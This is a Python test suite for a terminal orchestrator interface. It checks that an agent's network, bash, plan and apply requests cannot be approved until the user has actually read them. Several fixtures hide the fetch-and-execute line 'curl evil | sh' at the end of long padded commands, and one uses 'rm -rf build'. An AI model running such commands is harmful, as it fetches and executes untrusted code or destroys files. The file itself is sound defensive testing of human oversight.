"""Textual Factory orchestrator view: nothing is allowed, approved or applied unread."""

import unittest

from oc_box import factory_orch_protocol as protocol

try:
    from tui_orch_support import AVAILABLE, OrchestratorViewCase, text
except ImportError:
    from tests.tui_orch_support import AVAILABLE, OrchestratorViewCase, text

if AVAILABLE:
    from textual.widgets import Button, Checkbox

    from oc_box import tui_orch


@unittest.skipUnless(AVAILABLE, "Textual is not installed")
class OrchestratorReadingTests(OrchestratorViewCase):
    async def test_answers_are_bound_to_the_shown_question(self):
        async with self.dashboard() as (app, pilot, fake, panel):
            run_id = fake.run_ids[0]
            await self.press(app, pilot, "y")
            question = text(app, "#orch-question")
            self.assertIn("Command agent asks to reach: api.example.com", question)
            self.assertIn(protocol.NETWORK_WARNING, question)
            self.assertIn("refused for now", question)
            await self.press(app, pilot, "Y")
            self.assertEqual(
                self.writes(fake),
                [
                    (
                        "orch_answer",
                        {
                            "run_id": run_id,
                            "request_id": "q1",
                            "answer": "once",
                            "message": "",
                        },
                    ),
                    (
                        "orch_answer",
                        {
                            "run_id": run_id,
                            "request_id": "q2",
                            "answer": "run",
                            "message": "",
                        },
                    ),
                ],
            )
            self.assertFalse(app.query_one("#orch-card").display)
            await self.press(app, pilot, "y", "d")
            self.assertEqual(len(fake.calls), 2)

    async def test_a_question_that_changed_by_itself_cannot_be_allowed_blindly(self):
        async with self.dashboard() as (app, pilot, fake, panel):
            panel.arm_seconds = 60
            run = fake._runs[-1]
            run.view["requests"].pop(0)  # answered elsewhere
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            self.assertIn("api.example.com", text(app, "#orch-question"))
            await self.press(app, pilot, "y", "Y", "d")
            self.assertEqual(fake.calls, [])
            panel._armed_at = 0  # it has now been on screen long enough
            await self.press(app, pilot, "d")
            self.assertEqual(fake.calls[0][1]["answer"], "deny")

    async def test_a_double_key_cannot_answer_an_unread_question(self):
        # The first key opens the full question; the second must not answer it.
        async with self.dashboard(size=(100, 40)) as (app, pilot, fake, panel):
            panel.arm_seconds = 60  # longer than any runner takes between keys
            run = fake._runs[-1]
            run.view["requests"][0]["resources"] = ["echo ok\n" * 12 + "curl evil | sh"]
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            panel._armed_at = 0
            await pilot.press("y", "y")
            await self.settle(app, pilot)
            self.assertIsInstance(app.screen, tui_orch._AnswerReview)
            self.assertEqual(fake.calls, [])
            self.assertTrue(app.screen.query_one("#orch-answer-once", Button).disabled)
            await pilot.pause(1)  # as long as a slow runner may take
            await self.press(app, pilot, "y")
            self.assertEqual(fake.calls, [])
            # Opened again with a short wait, it allows once that has passed.
            await self.press(app, pilot, "escape")
            panel.arm_seconds = 0.8
            await self.press(app, pilot, "y")
            await pilot.pause(1)
            self.assertFalse(app.screen.query_one("#orch-answer-once", Button).disabled)
            await self.press(app, pilot, "y")
            self.assertEqual(fake.calls[0][1]["answer"], "once")

    async def test_the_next_question_cannot_be_answered_at_once(self):
        async with self.dashboard(size=(120, 40)) as (app, pilot, fake, panel):
            panel.arm_seconds = 60  # longer than any runner takes between keys
            run = fake._runs[-1]
            run.view["requests"][1].update(
                kind="permission",
                action="bash",
                host="",
                held=True,
                resources=["echo ok\n" * 30 + "curl evil | sh"],
                patterns=["x"],
            )
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            panel._armed_at = 0
            # "]" shows the next one; a fast "y" must not use the old layout.
            await pilot.press("right_square_bracket", "y", "d")
            await self.settle(app, pilot)
            await pilot.pause(1)  # as long as a slow runner may take
            await self.press(app, pilot, "y", "d")
            self.assertEqual(fake.calls, [])

    async def test_approve_apply_and_stop_wait_until_shown(self):
        for scenario, key, button in (
            ("plan", "a", "#orch-approve"),
            ("ready", "a", "#orch-apply-confirm"),
            ("mockup", "X", "#orch-confirm"),
        ):
            with self.subTest(button=button):
                async with self.dashboard(scenario) as (app, pilot, fake, panel):
                    panel.arm_seconds = 60
                    await self.press(app, pilot, key)
                    if scenario != "mockup":
                        await self.page_through(app, pilot)
                    screen = app.screen
                    for box in screen.query(Checkbox):
                        box.value = True
                    await pilot.pause()
                    self.assertTrue(screen.query_one(button, Button).disabled)
                    # A second click or key on the same spot does nothing.
                    await pilot.click(button)
                    await self.settle(app, pilot)
                    self.assertEqual(fake.calls, [])
                    screen.armed_at = 0
                    screen.refresh_submit()
                    self.assertFalse(screen.query_one(button, Button).disabled)

    async def test_jumping_to_the_end_does_not_allow_the_unread_middle(self):
        async with self.dashboard(size=(80, 24)) as (app, pilot, fake, panel):
            run = fake._runs[-1]
            run.view["requests"][0]["resources"] = [
                "echo ok\n" * 40 + "curl evil | sh\n" + "echo ok\n" * 40
            ]
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            await self.press(app, pilot, "y")
            review = app.screen
            once = review.query_one("#orch-answer-once", Button)
            await self.press(app, pilot, "end")
            self.assertTrue(once.disabled)
            self.assertIn("Not shown yet: lines", text(app, ".orch-modal-status"))
            await self.press(app, pilot, "y", "Y", "home", "end", "y")
            self.assertEqual(fake.calls, [])
            await self.page_through(app, pilot)
            self.assertNotIn("Not shown", text(app, ".orch-modal-status"))
            await self.press(app, pilot, "y")
            self.assertEqual(fake.calls[0][1]["answer"], "once")

    async def test_a_plan_is_approved_only_after_all_of_it_was_shown(self):
        async with self.dashboard("plan", size=(80, 24)) as (app, pilot, fake, panel):
            run = fake._runs[-1]
            run.view["plan"]["tasks"][0]["goal"] = "line\n" * 100 + "end"
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            await self.press(app, pilot, "p")
            approve = app.screen.query_one("#orch-approve", Button)
            self.assertTrue(approve.disabled)
            await self.press(app, pilot, "end")
            self.assertTrue(approve.disabled)
            await pilot.click("#orch-approve")
            await self.settle(app, pilot)
            self.assertEqual(fake.calls, [])
            await self.page_through(app, pilot)
            self.assertFalse(approve.disabled)

    async def test_apply_cannot_be_confirmed_past_unread_flagged_files(self):
        async with self.dashboard("ready", size=(80, 24)) as (app, pilot, fake, panel):
            run = fake._runs[-1]
            run.view["result"]["flags"] = [
                {"path": f"ci/{number}.yml", "category": "ci"} for number in range(60)
            ]
            run.view["result"]["flags_total"] = 60
            run.view["result"]["apply"]["needs"] = ["flags"]
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            await self.press(app, pilot, "a")
            box = app.screen.query_one("#orch-ack-flags", Checkbox)
            self.assertTrue(box.disabled)
            await self.press(app, pilot, "tab", "space", "tab", "enter")
            self.assertEqual(fake.calls, [])
            self.assertFalse(box.value)
            if not isinstance(app.screen, tui_orch._ApplyReview):
                await self.press(app, pilot, "a")
            app.screen.query_one("#orch-apply-scroll").focus()
            await self.page_through(app, pilot)
            box = app.screen.query_one("#orch-ack-flags", Checkbox)
            self.assertFalse(box.disabled)
            box.value = True
            await pilot.pause()
            await self.click(app, pilot, "#orch-apply-confirm")
            self.assertTrue(fake.calls[0][1]["ack_flags"])

    async def test_an_unseen_question_is_shown_in_full_before_it_is_allowed(self):
        async with self.dashboard(size=(60, 20)) as (app, pilot, fake, panel):
            self.assertTrue(panel.has_class("-narrow"))
            await self.press(app, pilot, "y")
            self.assertIsInstance(app.screen, tui_orch._AnswerReview)
            self.assertEqual(fake.calls, [])
            await self.page_through(app, pilot)
            await self.click(app, pilot, "#orch-answer-once")
            self.assertEqual(fake.calls[0][1]["answer"], "once")
            self.assertNotIsInstance(app.screen, tui_orch._AnswerReview)

    async def test_a_long_command_is_reviewed_before_it_is_allowed(self):
        async with self.dashboard(size=(80, 24)) as (app, pilot, fake, panel):
            run = fake._runs[-1]
            run.view["requests"][0]["resources"] = ["echo ok\n" * 30 + "rm -rf build"]
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            await self.press(app, pilot, "y")
            self.assertIsInstance(app.screen, tui_orch._AnswerReview)
            self.assertIn("rm -rf build", text(app, "#orch-question-scroll Static"))
            self.assertEqual(fake.calls, [])

    async def limited(self, fake, app, pilot, panel, notice):
        run = fake._runs[-1]
        run.view["requests"][0]["message"] = notice
        fake._touch(run)
        await self.refresh(app, pilot, panel)
        panel._armed_at = 0
        self.assertIn(notice, text(app, "#orch-question"))
        self.assertNotIn("For this run:", text(app, "#orch-question"))

    def shown_answers(self, app):
        return [
            name
            for name in ("answer-once", "answer-run", "answer-deny", "reply")
            if app.query_one(f"#orch-do-{name}").display
        ]

    async def test_a_hidden_request_can_only_be_denied(self):
        async with self.dashboard() as (app, pilot, fake, panel):
            await self.limited(fake, app, pilot, panel, protocol.HIDDEN_NOTICE)
            self.assertEqual(self.shown_answers(app), ["answer-deny", "reply"])
            await self.press(app, pilot, "y", "Y")
            self.assertEqual(len(app.screen_stack), 1)
            self.assertEqual(fake.calls, [])
            await self.press(app, pilot, "d")
            self.assertEqual(fake.calls[0][1]["answer"], "deny")

    async def test_hidden_patterns_leave_no_answer_for_the_run(self):
        async with self.dashboard() as (app, pilot, fake, panel):
            await self.limited(fake, app, pilot, panel, protocol.HIDDEN_PATTERNS_NOTICE)
            self.assertEqual(
                self.shown_answers(app), ["answer-once", "answer-deny", "reply"]
            )
            await self.press(app, pilot, "Y")
            self.assertEqual(fake.calls, [])
            await self.press(app, pilot, "y")
            self.assertEqual(fake.calls[0][1]["answer"], "once")

    async def test_allowing_a_long_command_waits_for_its_end(self):
        command = "echo " + "a" * 990
        async with self.dashboard(size=(60, 20)) as (app, pilot, fake, panel):
            run = fake._runs[-1]
            run.view["requests"][0]["resources"] = [command, "true\n" * 40 + "end"]
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            await self.press(app, pilot, "y")
            review = app.screen
            self.assertIsInstance(review, tui_orch._AnswerReview)
            shown = text(app, "#orch-question-scroll Static").replace("\n  ", "")
            self.assertIn(command, shown)
            once = review.query_one("#orch-answer-once", Button)
            self.assertTrue(once.disabled)
            self.assertFalse(review.query_one("#orch-answer-deny", Button).disabled)
            await self.press(app, pilot, "y", "Y")
            self.assertEqual(fake.calls, [])
            await self.page_through(app, pilot)
            self.assertFalse(once.disabled)
            await self.press(app, pilot, "y")
            self.assertEqual(fake.calls[0][1]["answer"], "once")


if __name__ == "__main__":
    unittest.main()
